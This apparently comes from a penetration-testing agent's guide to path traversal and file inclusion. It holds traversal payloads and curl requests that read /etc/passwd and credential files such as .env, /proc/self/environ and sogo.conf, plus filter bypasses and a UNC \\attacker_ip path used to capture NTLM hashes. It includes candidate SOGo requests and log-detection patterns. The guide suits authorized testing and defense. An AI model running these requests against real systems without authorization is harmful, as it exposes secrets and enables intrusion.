# Path Traversal / File Inclusion (WSTG-ATHZ-01)

Objective: find input vectors used in file operations, then break out of the intended directory to read/include arbitrary files.

**Enumerate candidate vectors** first: params with file-like names/values
(`?item=ikki.html`, `?file=content`, `?home=index.htm`), unusual file
extensions, and cookies that drive template/page selection
(`Cookie: ...TEMPLATE=flower`).

```bash
# Classic traversal — needs correct depth and OS knowledge (don't request
# /etc/passwd from an IIS box)
curl -s "https://<TARGET>/getUserProfile.jsp?item=../../../../etc/passwd"
```

**Scope note**: LFI→RCE via PHP wrappers (`php://filter`, `zip://`, `data://`) and RFI mechanics (the `allow_url_include` gate): `skill_ref('web-injection-other', 'file-command-injection')`.

Path separator/root differs by OS: Unix `/`, Windows `\` or `/` with a drive-letter root, classic Mac `:`. If the first payload fails, change encoding: double-encoding, Unicode variants, null-byte.

- `../` stripped or refused: give the absolute path (`/etc/passwd`, `C:\Windows\win.ini`). It works where the value is used alone or joined by a function that an absolute path resets (Python `os.path.join`, .NET `Path.Combine`), not behind a concatenated folder.
- The value must start with the application's folder: keep it and climb from there (`/var/www/images/../../../etc/passwd`).
- A required extension: `../../../etc/passwd%00.png` (the check sees `.png`, the file call stops at the NUL). PHP before 5.3.4 and Java before 7u40; later ones refuse the path.

**Windows-specific quirks**: shell commands silently ignore trailing `<`/`>`, unmatched quotes, and extra `./`/`../nonexistent/../` segments appended to a valid filename — useful for defeating naive extension-suffix blocklists. Windows API calls strip trailing periods and spaces from filenames outright. **UNC paths** (`\\attacker_ip\share\file`) can make the app reach out over SMB — if it does, the Windows box may leak its machine account's NTLM hash to your listener (capturable/crackable), and UNC can also reach files on shares the app has access to but you don't directly. **NT device namespace** paths (`\\.\GLOBALROOT\Device\HarddiskVolume1\`, `\\.\CdRom0\`) can reference raw volumes bypassing normal drive-letter ACLs.

**Gray-box**: grep the source for inclusion sinks directly —
```
PHP:      include(), include_once(), require(), require_once(), fopen(), readfile()
JSP:      java.io.File(), java.io.FileReader()
ASP:      include file, include virtual
```
For PHP specifically: `(include|require)(_once)?\s*['"(]?\s*\$_(GET|POST|COOKIE)` flags direct user-input-to-inclusion flows fast. Also check "sanitizing" functions that strip `../` — naive single-pass replacement is bypassed by overlapping sequences:
```php
// filename = Request.QueryString("file"); Replace(filename, "/","\"); Replace(filename, "..\","");
```
```
file=....//....//boot.ini
file=....\\....\\boot.ini
```
(the inner `..` survives the single-pass replace, and the leftover dots/slashes reassemble a valid traversal).

**From a read to what it opens.** `/etc/passwd` proves the read; the application's own files are what it is worth. Follow the names, one request at a time, each file telling the next:

1. The process: `/proc/self/cmdline` names the start file, `/proc/self/environ` the settings, `/proc/self/cwd/<file>` reaches the application's directory where links are followed. On Windows, `web.config` of the site's root.
2. The start file and the configuration: `.env`, the framework's settings, `package.json`, `requirements.txt`, `WEB-INF/web.xml`, and the host names, routes and modules they name.
3. The files those name: route tables, the code of the routes that take input or check a role. Not the whole application.

Where nothing names a file, another answer for a directory that exists than for one that does not gives the directories. Keep each file as it came under `loot/`; a credential in one is recorded by reference (`record_cred`), its value nowhere else. Then read them as code (`skill_load('code-audit-methodology')`): a route no page links, a check one route lacks, a query built from input, a key written in the code. Each is a lead with the file and line as what was seen, proved on the live target. The rules of engagement bound what is read: name in the hand-back what was left.

**Write primitive to execution without direct web reachability**: a traversal or upload that writes a file outside the intended directory is only half the chain. Characterise the write first: create, overwrite or append; which directory, filename, extension and byte contents you control; encoding conversions; whether symlinks follow; what triggers processing. Then inventory internal resolvers that would consume the written file — view/template search paths, autoloaders and include paths, plugin/extension directories, bootstrap/config files, job/queue hooks, compiled-template and cache directories. Test with a harmless marker file and the normal application route (not by requesting the written file directly); an HTTP extension allowlist does not block inclusion from an internal resolver. The IIS webroot chain in `skill_ref('web-business-logic', 'file-upload')` is one instance; PHP file-source escalation is in `skill_ref('web-injection-other', 'php-lfi-chains')`.

Tools: DotDotPwn, wfuzz traversal wordlist, ZAP/Burp, feroxbuster.

## A static file route that takes a backslash for a separator: path traversal on Unix

**Assumption:** the router and the file layer cut a path at the same characters, so a resource name without `/` is a file of the resource folder. Where the router cuts at `/` alone and the runtime also takes `\` for a separator, `..\..\x` arrives as one name and leaves the folder, on Unix too.

**Signal:** static files served by the application server itself and not by the web server in front, often without a login: the SOGo webmail's static resource routes `/SOGo/y/` and `/SOGo/WebServerResources/` (its framework SOPE cuts at `/`, the GNUstep runtime below at both). The proxy has to pass the backslash raw: nginx with a plain `proxy_pass http://backend;`, Apache's `ProxyPass` with `nocanon`. In source: a name check that knows `/` or `../` only, over a runtime or library with a second separator.

**Test** (reads only). These are candidate requests: for SOGo no working one is published. Start inside the folder, with a file the page loads anyway:

```bash
R='https://<HOST>/SOGo/WebServerResources'; F='<a file of that folder the login page loads>'
W='%{http_code} %{size_download} %{content_type}\n'
curl -sS --path-as-is -o /dev/null -w "$W" "$R/$F"            # the file
curl -sS --path-as-is -o /dev/null -w "$W" "$R/no-such-$F"    # control: a missing name
curl -sS --path-as-is -o /dev/null -w "$W" "$R/.\\$F"         # `.\` and the file: the same bytes if `\` separates
curl -sS --path-as-is "$R/..\\..\\..\\..\\..\\..\\etc\\hostname"  # only then: a harmless file, a few depths, one request each
```

`%5c` for `\` is a second candidate, for a proxy that refuses the raw character and an application that decodes the name later; that a published filter rule blocks it does not show that it works.

**Proof:** the known content of the harmless file in the body, where the missing name gives none. `.\` alone returning the file shows that the runtime separates there, not yet that a name leaves the folder. Stop at the harmless file: `sogo.conf`, which the service can read, holds the database, LDAP and other passwords, and that is the rating, not the next request.

**Not it:**
- A `200` with the login page or an empty body: compare the body, never the status alone.
- `400` or `403` from the proxy: the raw character does not get through. That says nothing of the application, which may answer on a port of its own (SOGo's is 20000).
- `403` or `404` from the application to every form: a fixed handler refuses any name with `/` or `\` in it.
- A Windows host, where `\` is the ordinary separator: the encodings above.

**With the logs at hand** (a foothold, an owner who shares them): the service may have been read before you. Leave out your own requests. A `200` on such a line is very probably a file read, and the line names the file. Tell the operator at once, with the names: where one is a configuration, its passwords are to be changed as a precaution, and where the logs have gaps the client decides on it.

```bash
zgrep -HE '"[A-Z]+ [^ ?"]*/(y|WebServerResources)/[^ ?"]*(\\|%(25)?(5[Cc]|2[Ff]))' /var/log/nginx/*access* /var/log/apache2/*access* /var/log/sogo/sogo.log*
```

**Next:** the proxy's other readings of a path → `skill_ref('web-config', 'infra-proxy')`; the same check in source → `skill_ref('code-audit-methodology', 'authz-mechanism-mapping')` § Shared fields across components.
